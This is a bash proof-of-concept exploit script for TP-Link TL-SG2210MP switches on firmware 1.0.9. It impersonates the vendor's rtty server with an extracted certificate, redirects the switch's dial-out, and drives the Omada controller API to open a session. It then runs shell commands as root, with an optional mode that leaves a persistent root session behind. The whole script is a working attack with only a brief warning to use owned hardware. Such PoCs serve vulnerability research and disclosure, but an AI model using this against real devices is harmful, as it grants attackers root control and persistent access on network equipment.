#!/usr/bin/env bash
# Steps 2-4 of the PoC: prove root command execution on a TL-SG2210MP v1 running stock 1.0.9.
#
#   1. serve the extracted TP-Link identity with rttys 4.1.1 on $DEV_PORT
#   2. redirect the switch's rtty dial-out (29816) to it  -- see the note printed below
#   3. ask the controller to open a Terminal session for the switch
#   4. run commands as root through rttys' /cmd API, bypassing the TP-Link CLI shell
#
# Only run this against hardware you own. Adoption pushes controller site config (VLANs, port
# profiles, PoE) to the switch: use a fresh site with defaults, or a PoE-off profile will drop
# anything the switch powers.
#
# Required environment:
#   SWITCH_IP   switch management address            (e.g. 192.168.1.101)
#   SWITCH_MAC  dash-separated, upper case           (e.g. 00-11-22-33-44-55)
#   CTRL_URL    controller base URL                  (e.g. https://192.168.1.2:8043)
#   CTRL_IP     controller address as the switch sees it
#   OMADA_USER / OMADA_PASS   controller login
# Optional: CERT_DIR (default: this script's directory, which has real.chain/real.key), RTTYS (path to the rttys 4.1.1 binary), DEV_PORT (29899),
#           PERSIST=1 to leave a controller-independent session behind.
set -euo pipefail

: "${SWITCH_IP:?}" "${SWITCH_MAC:?}" "${CTRL_URL:?}" "${CTRL_IP:?}" "${OMADA_USER:?}" "${OMADA_PASS:?}"
CERT_DIR=${CERT_DIR:-$(cd "$(dirname "$0")" && pwd)}
RTTYS=${RTTYS:-$CERT_DIR/rttys}
DEV_PORT=${DEV_PORT:-29899}
API=https://127.0.0.1:5913
PERSIST=${PERSIST:-0}

say() { printf '%s %s\n' "$(date +%T)" "$*" >&2; }
die() { say "ERROR: $*"; exit 1; }
hex32() { python3 -I -c 'import secrets; print(secrets.token_hex(16))'; }
py() { python3 -I -c "$@"; }

for f in real.chain real.key; do [ -r "$CERT_DIR/$f" ] || die "missing $CERT_DIR/$f (they ship next to this script; extract-cert.sh recreates them)"; done
[ -x "$RTTYS" ] || die "need the rttys 4.1.1 binary at $RTTYS (5.x changed the command framing and will not work)"

dev_online() {
	curl -sk -m5 "$API/devs" 2>/dev/null | py '
import json, sys
sys.exit(0 if any(d["id"] == sys.argv[1] and d["online"] for d in json.load(sys.stdin)) else 1)' "$1"
}
wait_for() { local end=$(( $(date +%s) + $1 )); shift; until "$@"; do [ "$(date +%s)" -lt "$end" ] || return 1; sleep 2; done; }

# Run one /bin/sh -c on the switch as root. rttys /cmd uses execvp, so the CLI login shell is
# never involved. Output is a NUL-terminated string capped near 44 KB of base64: text only.
rcmd() {
	local body
	body=$(py 'import json,sys; print(json.dumps({"username":"root","password":"","cmd":"/bin/sh","params":["-c",sys.argv[1]],"env":{}}))' "$2")
	curl -sk -m60 -X POST "$API/cmd/$1?wait=50" -H 'Content-Type: application/json' -d "$body" | py '
import base64, json, sys
d = json.load(sys.stdin)
if "code" not in d: sys.exit("rttys: %s" % d)
sys.stdout.write(base64.b64decode(d.get("stdout") or "").decode("utf-8", "replace"))'
}

# 1. rttys, presenting the chain the firmware pins.
if ! curl -sk -m5 -o /dev/null "$API/devs"; then
	say "starting rttys on :$DEV_PORT with the TP-Link identity"
	setsid "$RTTYS" run --addr-dev ":$DEV_PORT" --addr-user 127.0.0.1:5913 \
		--ssl-cert "$CERT_DIR/real.chain" --ssl-key "$CERT_DIR/real.key" \
		--db "sqlite://$CERT_DIR/rttys.db" --log "$CERT_DIR/rttys.log" </dev/null >/dev/null 2>&1 &
	wait_for 20 curl -sk -m3 -o /dev/null "$API/devs" || die "rttys did not start; see $CERT_DIR/rttys.log"
fi

cat >&2 <<NOTE
--- the redirect must be in place before the next step ---
The switch dials its controller on 29816. Send that to us, e.g. with firewalld on the host the
switch routes through:
  firewall-cmd --add-rich-rule='rule family="ipv4" source address="$SWITCH_IP" \\
    forward-port port="29816" protocol="tcp" to-port="$DEV_PORT"'
(or nftables/iptables REDIRECT, or run rttys on 29816 on the controller host itself).
NOTE

# 2. Controller login.
CID=$(curl -sk -m10 -f "$CTRL_URL/api/info" | py 'import json,sys; print(json.load(sys.stdin)["result"]["omadacId"])') \
	|| die "controller not reachable at $CTRL_URL"
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
TOKEN=$(curl -sk -m15 -c "$JAR" -b "$JAR" -X POST "$CTRL_URL/$CID/api/v2/login" \
	-H 'Content-Type: application/json' \
	-d "$(py 'import json,sys; print(json.dumps({"username":sys.argv[1],"password":sys.argv[2]}))' "$OMADA_USER" "$OMADA_PASS")" |
	py 'import json,sys; d=json.load(sys.stdin); sys.exit("login errorCode %s: %s" % (d.get("errorCode"), d.get("msg"))) if d.get("errorCode") else print(d["result"]["token"])')
api() { curl -sk -m20 -c "$JAR" -b "$JAR" -X "$1" "$CTRL_URL/$CID/api/v2$2" -H "Csrf-Token: $TOKEN" -H 'Content-Type: application/json' ${3:+-d "$3"}; }
SITE=$(api GET '/sites?currentPage=1&currentPageSize=100' | py 'import json,sys; print(json.load(sys.stdin)["result"]["data"][0]["id"])')
say "controller $CID, site $SITE"

# 3. Open a Terminal session. The switch acts on it only once it has reconnected to the
#    controller, so retry until its rtty client registers with us.
BODY=$(py 'import json,sys; print(json.dumps({"deviceInfos":[{"sessionInfos":[{"deviceMac":sys.argv[1],"sessionId":sys.argv[2]}],"deviceType":2}]}))' "$SWITCH_MAC" "$(hex32)")
open_session() { api POST "/sites/$SITE/terminal/session/open" "$BODY" >/dev/null; wait_for 30 dev_online "$SWITCH_MAC"; }
say "opening a Terminal session for $SWITCH_MAC"
wait_for 600 open_session || die "the switch never dialed us: check the redirect and that it is adopted"

# 4. Proof.
say "--- root on $SWITCH_IP ---"
rcmd "$SWITCH_MAC" 'echo "uid=$(cat /proc/self/status | grep ^Uid)"; uname -a; cat /proc/mtd'

if [ "$PERSIST" = 1 ]; then
	# Controller-independent session. Order matters: -f root -a -s, token exactly 32 hex,
	# -i 5 (rttys 4.1.1 reaps -i 10, and the client rejects -i 3).
	rcmd "$SWITCH_MAC" "(/usr/bin/rtty -I POC -h $CTRL_IP -p 29816 -t $(hex32) -i 5 -f root -a -s >/dev/null 2>&1 </dev/null &)" >/dev/null
	wait_for 30 dev_online POC || die "the persistent client did not register"
	say "persistent session POC online; the controller can be stopped now"
fi
